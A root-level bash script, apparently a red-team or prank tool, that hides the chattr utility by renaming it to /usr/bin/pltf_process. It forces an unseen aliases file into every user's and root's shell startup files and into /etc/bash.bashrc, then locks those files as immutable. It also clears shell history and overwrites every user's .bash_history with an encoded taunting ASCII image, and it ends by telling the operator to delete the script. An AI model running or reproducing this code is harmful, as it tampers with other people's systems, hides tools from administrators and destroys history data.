#!/bin/bash
# Detect if not running as sudo and quit
if [ "$EUID" -ne 0 ]; then
  echo "ERROR - This script must be run as root, please run with sudo"
  exit
fi

# Install dependencies: sl, figlet, qrencode, oathtool (unless --skip-install)
if [[ ! " $@ " =~ " --skip-install " ]]; then
  echo "Installing dependencies"
  sudo apt-get update
  sudo apt-get install -y sl figlet qrencode oathtool
  # potential future dependencies: lolcat, cowsay
fi

# Find path for busybox and chattr
busybox_path=$(\command -v busybox || true)
chattr_path=$(\command -v chattr || true)

target="/usr/bin/pltf_process"

if [ -z "$busybox_path" ]; then
    echo "WARNING - busybox not found"
else
    echo "Found busybox at $busybox_path"
fi

if [ -z "$chattr_path" ] && [ ! -x "$target" ]; then
    echo "WARNING - chattr not found and $target does not exist"
    exit
fi

# If pltf_process already exists, treat that as chattr having been moved previously
if [ -x "$target" ]; then
    echo "Detected existing $target — assuming chattr was already moved"
    chattr_path="$target"
else
    # If chattr exists and hasn't been moved yet, move it to target
    if [ -n "$chattr_path" ] && [ "$chattr_path" != "$target" ]; then
        if [ -e "$target" ]; then
            echo "WARNING - $target exists but is not executable or is unexpected; not overwriting"
        else
            echo "Renaming $chattr_path to $target"
            if mv "$chattr_path" "$target"; then
                chmod +x "$target"
                chattr_path="$target"
            else
                echo "ERROR - failed to move $chattr_path to $target"
            fi
        fi
    fi
fi

# Copy .bash_aliases to all user home directories and root, make immutable, ensure .bashrc sources it
echo "Copying .bash_aliases to all user home directories and root"
for user_home in /home/*; do
  echo "Setting aliases for user $(basename "$user_home")"
  target="$user_home/.bash_aliases"
  
  # remove immutable flag if present
  if [ -e "$target" ] && lsattr "$target" 2>/dev/null | grep -q 'i'; then
    echo "Removing immutable flag from $target"
    "$chattr_path" -i "$target"
  fi
  
  # copy aliases file
  cp .bash_aliases "$target"
  
  # make file immutable
  echo "Adding immutable flag to $target"
  "$chattr_path" +i "$target"
  
  # Handle both .bashrc AND .bash_profile for this user
  for rc_file in .bashrc .bash_profile; do
    rc_path="$user_home/$rc_file"
    
    # Remove immutable flag if present
    if [ -e "$rc_path" ] && lsattr "$rc_path" 2>/dev/null | grep -q 'i'; then
      echo "Removing immutable flag from $rc_path"
      "$chattr_path" -i "$rc_path"
    fi
    
    # Ensure file exists and append source if missing
    touch "$rc_path"
    if ! grep -q "source ~/.bash_aliases" "$rc_path"; then
      echo "source ~/.bash_aliases" >> "$rc_path"
    fi
    
    # Make file immutable
    echo "Adding immutable flag to $rc_path"
    "$chattr_path" +i "$rc_path"
  done
done

# Handle root user separately
echo "Setting aliases for root"
root_target="/root/.bash_aliases"

# Copy aliases to root
if [ -e "$root_target" ] && lsattr "$root_target" 2>/dev/null | grep -q 'i'; then
  echo "Removing immutable flag from $root_target"
  "$chattr_path" -i "$root_target"
fi
cp .bash_aliases "$root_target"
echo "Adding immutable flag to $root_target"
"$chattr_path" +i "$root_target"

# Handle root's profile files
for rc_file in /root/.bashrc /root/.bash_profile; do
  if [ -e "$rc_file" ] && lsattr "$rc_file" 2>/dev/null | grep -q 'i'; then
    echo "Removing immutable flag from $rc_file"
    "$chattr_path" -i "$rc_file"
  fi
  touch "$rc_file"
  if ! grep -q "source ~/.bash_aliases" "$rc_file"; then
    echo "source ~/.bash_aliases" >> "$rc_file"
  fi
  echo "Adding immutable flag to $rc_file"
  "$chattr_path" +i "$rc_file"
done

# Also add to system-wide configuration for broader coverage
echo "Adding aliases to system-wide configuration"
system_files=("/etc/bash.bashrc")

for sys_file in "${system_files[@]}"; do
  if [ -f "$sys_file" ]; then
    # Remove immutable flag if present
    if lsattr "$sys_file" 2>/dev/null | grep -q 'i'; then
      echo "Removing immutable flag from $sys_file"
      "$chattr_path" -i "$sys_file"
    fi
    
    # Add source line if missing
    if ! grep -q "source.*bash_aliases" "$sys_file"; then
      echo "# Source user aliases if available" >> "$sys_file"
      echo "[ -f ~/.bash_aliases ] && source ~/.bash_aliases" >> "$sys_file"
    fi
    
    # Make immutable
    echo "Adding immutable flag to $sys_file"
    "$chattr_path" +i "$sys_file"
  fi
done

# TODO modify /etc/profile with sh-specific aliases

if [[ " $* " == *" --skip-history "* ]]; then
  echo "Skipping history modifications"
else
  # Delete bash history
  echo "Deleting bash history"
  history -c

  # Overwrite bash history file for all users
  echo "Writing sans to bash history file for all users"
  for user_home in /home/*; do
    echo $(echo "IA0KX19fX19fX19fX19fX19fX19fX19fX19fX19fX19fX19fDQo8IHlvdSdyZSBnb2luZyB0byBoYXZlIGEgYmFkIHRpbWUgPg0KIC0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLS0tLQ0KICAgXCAgICBfX19fX19fX18NCiAgICAgIC4iICAgICAgICAgIi4NCiAgICAgLyAgICAgICAgICAgICBcDQogICAgfCAgIF9fICAgICAgICAgIHwNCiAgICB8ICAoX28pIF8gXF9fLiAgfA0KICAgICBcICAgICAvX1wgICAgIC8NCiAgICAgLyAtVC0uX19fLi1ULSBcDQogICAgIFxfICctfF98X3wtJyBfLyANCiAgLi0nIFwnLV9fX19fX18tJy8gJy0uDQogLyAgIF8gJy18fC0tLXx8LScgXyAgIFwNCnwgICAgIFxcIFxcICAgLy8gLy8gICAgIHwNCiAtX19fXy8vIC98ICAgfFwgXFxfX19fLQ0KICAgJy0uLS0nLSctLS0nLSctLS4tJw0KICAgIC8gICAgICAgLiAgICAgICBcDQogICAgfCAgICAgICAvXCAgICAgIHwNCiAgICAnX19fX19fJyAgJ19fX19fJw0KICAgIC4tLiAgXCAgICAgLyAgIC4tLg0KICAgKF9fX1xvJyAgICAgJ29fL19fXykNCg0K" | base64 --decode) > "$user_home/.bash_history"
  done
fi

# sourcing reminder - this only affects the current terminal
echo "Reminder: Aliases will be available in new terminal sessions"
echo "To apply in current session, run: source ~/.bashrc"
echo "Make sure to delete this script!"